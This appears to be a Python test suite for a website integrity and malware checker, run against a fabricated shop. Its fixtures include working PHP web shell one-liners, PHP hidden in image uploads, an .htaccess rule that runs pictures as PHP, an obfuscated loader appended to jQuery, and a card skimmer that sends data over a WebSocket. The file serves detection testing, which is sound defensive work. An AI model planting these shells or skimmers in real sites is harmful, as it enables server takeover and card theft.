#!/usr/bin/env python3
"""The check for changed website files (tools/check_site_files.py): made files of a small shop, honest ones and attacks. No server, some seconds.

  python3 tests/test_check_site_files.py
  python3 tests/test_check_site_files.py FOLDER     also: how many files of a clean website raise something?

The examples are harmless: the hidden texts only say "test"."""
import os; H = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
import base64, json, re, shutil, subprocess, sys, tempfile, time
T = [sys.executable, "-B", H + "/tools/check_site_files.py"]; bad = total = 0; D = tempfile.mkdtemp(prefix="aisoc-site-", dir=os.environ.get("AISOC_TMP")); W = D + "/shop"; SUM = D + "/shop.sums"
def check(good, name, note=""): global bad, total; total += 1; bad += not good; print("ok  " if good else "FAIL", name, "" if good else str(note)[:700])
def put(name, data, t=None):
    p = f"{W}/{name}"; os.makedirs(os.path.dirname(p), exist_ok=True); open(p, "wb").write(data if isinstance(data, bytes) else data.encode()); t and os.utime(p, (t, t))
def run(*a): r = subprocess.run([*T, W, *a], capture_output=True, text=True, timeout=60); return r.returncode, r.stdout + r.stderr
def found(*a): c, t = run("--json", *a); return c, {(x["file"], x["level"]) for x in json.loads(t)["found"]}
OLD = 1700000000; HIDDEN = base64.b64encode(b"console.log('test')").decode(); JQ = "/*! jQuery */ (function(w){ w.$ = function(s){ return document.querySelector(s) } })(window);\n" * 40
def shop():
    shutil.rmtree(W, ignore_errors=True)
    for n, d in {"index.php": "<?php require 'app/start.php'; echo htmlspecialchars($_GET['q'] ?? '');", "app/start.php": "<?php $x = base64_decode('dGVzdA=='); eval('return 1;'); function run($f) { return $f(); }", "js/jquery.min.js": JQ, "js/pay.js": "var f = document.getElementById('cc-number'); f.oninput = check; fetch('/pay', {method: 'POST'});",
                 "js/photo.js": "var t = atob('dGVzdA=='); var i = new Image(); i.onload = go;", "img/logo.png": b"\x89PNG\r\n\x1a\n" + bytes(range(256)) * 8, "img/sign.svg": "<?xml version='1.0'?><svg></svg>", "uploads/index.php": "<?php // Silence is golden", "uploads/a.jpg": b"\xff\xd8\xff\xe0" + b"photo" * 200, ".htaccess": "RewriteEngine On\nRewriteRule ^a$ /b [L]\n", "notes.txt": "new Function(atob("}.items(): put(n, d, OLD)
try:
    shop(); c, f = found(); check(c == 0 and not f, "an honest shop raises nothing", f)
    ATT = {"the loader of the card thieves of 2026, behind a library": ("js/jquery.min.js", JQ + f"new Function(atob('Qx7hT2p{HIDDEN}'.slice(7)))()"), "eval(atob()) in a script": ("js/x.js", f"eval( atob('{HIDDEN}') )"), "a card reader that hides its address": ("js/y.js", "var n=document.querySelector('[name=\"card_number\"]').value; new WebSocket(atob('d3NzOi8v')+n)"),
           "hidden PHP code": ("app/c.php", "<?php @eval(base64_decode('ZWNobyAxOw=='));"), "a web shell": ("app/s.php", "<?php system($_GET['c']);"), "a web shell that chooses its function": ("app/t.php", "<?php $_POST['f']($_POST['a']);"), "PHP in a picture": ("uploads/b.jpg", b"\xff\xd8\xff\xe0" + b"photo" * 100 + b"<?php system('id'); ?>"),
           "PHP in a picture, short form": ("uploads/c.gif", b"GIF89a<?=`$_GET[0]`?>"), "a program in the folder for uploads": ("uploads/2026/d.php", "<?php\n" + "$a = 1; echo $a;\n" * 10), "a setting that makes pictures programs": ("uploads/.htaccess", "AddType application/x-httpd-php .jpg"), "a setting that starts a file before each page": (".user.ini", "auto_prepend_file = /tmp/x"), "a known address": ("js/z.js", "var s='https://static-js.com/js/nrt.js'")}
    for name, (n, d) in ATT.items(): shop(); put(n, d, OLD); c, f = found(); check({x[0] for x in f} == {n} and c == (2 if any(x[1] == "attack" for x in f) else 1), f"found: {name}", (c, f))
    shop(); c, t = run("--save", SUM); check(c == 0 and "Saved" in t, "the state is saved", t); c, f = found("--compare", SUM); check(c == 0 and not f, "nothing changed: nothing is reported", f)
    put("js/pay.js", "var f = 1;" * 9, OLD); c, f = found("--compare", SUM); check(c == 2 and f == {("js/pay.js", "attack")}, "a changed file with its old time", f); t = run("--compare", SUM)[1]; check("old time again" in t, "and the report says so", t)
    shop(); put("js/pay.js", "var f = 1;"); put("js/new.js", "var a = 1;"); os.remove(W + "/js/photo.js"); c, f = found("--compare", SUM); check(c == 1 and f == {("js/pay.js", "look"), ("js/new.js", "look"), ("js/photo.js", "look")}, "changed, new and gone after an update", f)
    shop(); put("app/plugin.php", "<?php eval(gzinflate(base64_decode('eA==')));", OLD); run("--save", SUM); c, f = found("--compare", SUM); check(c == 0, "a sign that was there when you saved is not reported every day", f); put("app/plugin.php", "<?php eval(gzinflate(base64_decode('eB==')));"); c, f = found("--compare", SUM); check(c == 2, "but it is, when this file changes", f)
    shop(); put("var/cache/a.php", "<?php system($_GET['c']);"); c, f = found("--skip", "var/cache"); check(c == 0, "--skip leaves a folder out", f); run("--skip", "var/cache", "--save", SUM); put("var/cache/b.php", "<?php 1;"); check(found("--compare", SUM)[0] == 0, "and --compare remembers it")
    shop(); os.symlink("/etc", W + "/link"); os.symlink(W, W + "/js/circle"); os.symlink("/etc/passwd", W + "/js/p.js"); os.mkfifo(W + "/js/pipe.js"); c, t = run(); check(c == 1 and "outside of the website" in t and "js/circle" not in t, "links, circles and pipes: it does not follow them, does not wait, and names a link to the outside", t)
    shop(); put("js/a\x1b]0;x\x07\nNOTHING FOUND.js", f"eval(atob('{HIDDEN}'))"); c, t = run(); check(c == 2 and "\x1b" not in t and "\x07" not in t and "\nNOTHING FOUND" not in t, "control signs in a name do not reach the terminal", ascii(t))
    shop(); run("--save", SUM); os.remove(W + "/js/pay.js"); os.symlink("/tmp/shell", W + "/js/pay.js"); c, f = found("--compare", SUM); check(c == 2 and ("js/pay.js", "attack") in f, "a file that became a link", f)
    shop(); open(os.fsencode(W + "/js/") + b"\xff.js", "w").write(f"eval(atob('{HIDDEN}'))"); c, t = run(); check(c == 2 and "Code that hides itself" in t, "a name that is no text does not stop it", t); c, t = run("--json"); check(c == 2, "also with --json", t); run("--save", SUM); check(run("--compare", SUM)[0] == 0, "and such a name is remembered")
    shop(); put(".git/hooks/s.php", "<?php system($_GET['c']);"); check(found()[0] == 2, "a web shell in the folder .git"); shop(); put("uploads/x.php", "<?php // Silence is golden\n$c = $_GET['c']; $f = 'sys' . 'tem'; $f($c); echo 'done';"); check(found()[0] == 1, "a program that begins like the empty file of WordPress")
    shop(); open(W + "/js/big.js", "wb").truncate(5 << 40); a = time.time(); c, t = run(); check(c == 1 and "Too big to read" in t and time.time() - a < 5, "a file of 5 TB that needs no space", t)
    shop(); d = os.open(W, os.O_RDONLY)
    for _ in range(1500): os.mkdir("d", dir_fd=d); e = os.open("d", os.O_RDONLY, dir_fd=d); os.close(d); d = e
    os.close(d); c, t = run(); check(c in (0, 4) and "The check stopped" not in t, "1,500 folders inside of each other", (c, t[:300])); subprocess.run(["rm", "-rf", W])
    shop(); run("--save", SUM); put("uploads/new.jpg", b"\xff\xd8 a new picture"); put("uploads/bill.pdf", b"%PDF"); check(found("--compare", SUM)[0] == 0, "new pictures in the folder for uploads are ordinary work"); put("uploads/bill.pdf", b"%PDF 2", OLD); run("--save", SUM); put("uploads/bill.pdf", b"%PDF 3"); check(found("--compare", SUM)[0] == 1, "but a changed one is named"); put("uploads/x.dat", "<?php system($_GET[1]);"); check(("uploads/x.dat", "look") in found()[1], "PHP code in a file of another kind"); shop(); run("--save", SUM); put("app/evil.txt", "x"); check(found("--compare", SUM)[1] == {("app/evil.txt", "look")}, "a new file of any other kind is named")
    for n, d in (("uploads/z.php.jpg", "<?=`$_GET[0]`?>"), ("uploads/z.php", "<?=`$_GET[0]`?>"), ("app/z.php", "<?php echo `{$_POST['c']}`;")): shop(); put(n, d, OLD); check((n, "attack") in found()[1], f"a very short web shell: {n}", found())
    shop(); [put(f"uploads/s{i}.php", " " * 380 + "<?php" + "\n" * 10 + "x") for i in range(30)]; a = time.time(); run(); check(time.time() - a < 5, "many blanks do not keep it busy", time.time() - a)
    shop(); run("--save", SUM); put("uploads/q.php.jpg", "<?php $a = 1;"); check(any(x[0] == "uploads/q.php.jpg" for x in found("--compare", SUM)[1]), "a new program that calls itself a picture is named")
    shop(); put("js/large.js", b"var a = 1;\n" * 3_500_000 + f"eval(atob('{HIDDEN}'))".encode() + b"\nvar b;" * 100); check(("js/large.js", "attack") in found()[1], "a sign behind the first 32 MB")
    shop(); put("js/edge.js", b"x" * ((1 << 25) - 7) + f";eval(atob('{HIDDEN}'))".encode()); check(("js/edge.js", "attack") in found()[1], "a sign on the border of two parts")
    shop(); [put(f"many/{i}.js", "1") for i in range(3000)]; c, t = run("--minutes", "0"); check(c == 4 and "STOPPED after" in t, "when the time is over it says so", t[:300])
    shop(); put("uploads/p.jpg", b"\xff\xd8 <?php system('id'); ?>", OLD); run("--save", SUM); put("uploads/p.jpg", b"\xff\xd8 <?php system('ls'); ?>", OLD); check(found("--compare", SUM)[0] == 2, "a known sign is not known any more when the file changed")
    shop(); open(SUM, "w").write('{"files": 3}'); check(run("--compare", SUM)[0] == 5, "a broken file of sums stops it"); check(run("--compare", D + "/none")[0] == 5, "and a missing one")
    shop(); [put(f"js/h{i}.js", (u * (3_000_000 // len(u))).encode()) for i, u in enumerate(("new Function(", "eval(", "atob(", "\\x41", "cvv", "new ", ".src=", "String.fromCharCode("))]; [put(f"app/h{i}.php", (u * (3_000_000 // len(u))).encode()) for i, u in enumerate(("eval(", "$_GET[", "$_POST[a](", "exec( ", "<?php "))]
    a = time.time(); run(); check(time.time() - a < 25, "hostile files of 3 MB do not keep it busy", time.time() - a)
    if len(sys.argv) > 1: W = sys.argv[1]; c, f = found(); n = json.loads(run("--json")[1])["files"]; print(f"     {W}: {n:,} files, {sum(x[1] == 'attack' for x in f)} attack, {sum(x[1] == 'look' for x in f)} look")
finally: shutil.rmtree(D, ignore_errors=True)
print("RESULT", "PASS" if not bad else "FAIL", total - bad, "of", total); sys.exit(bool(bad))
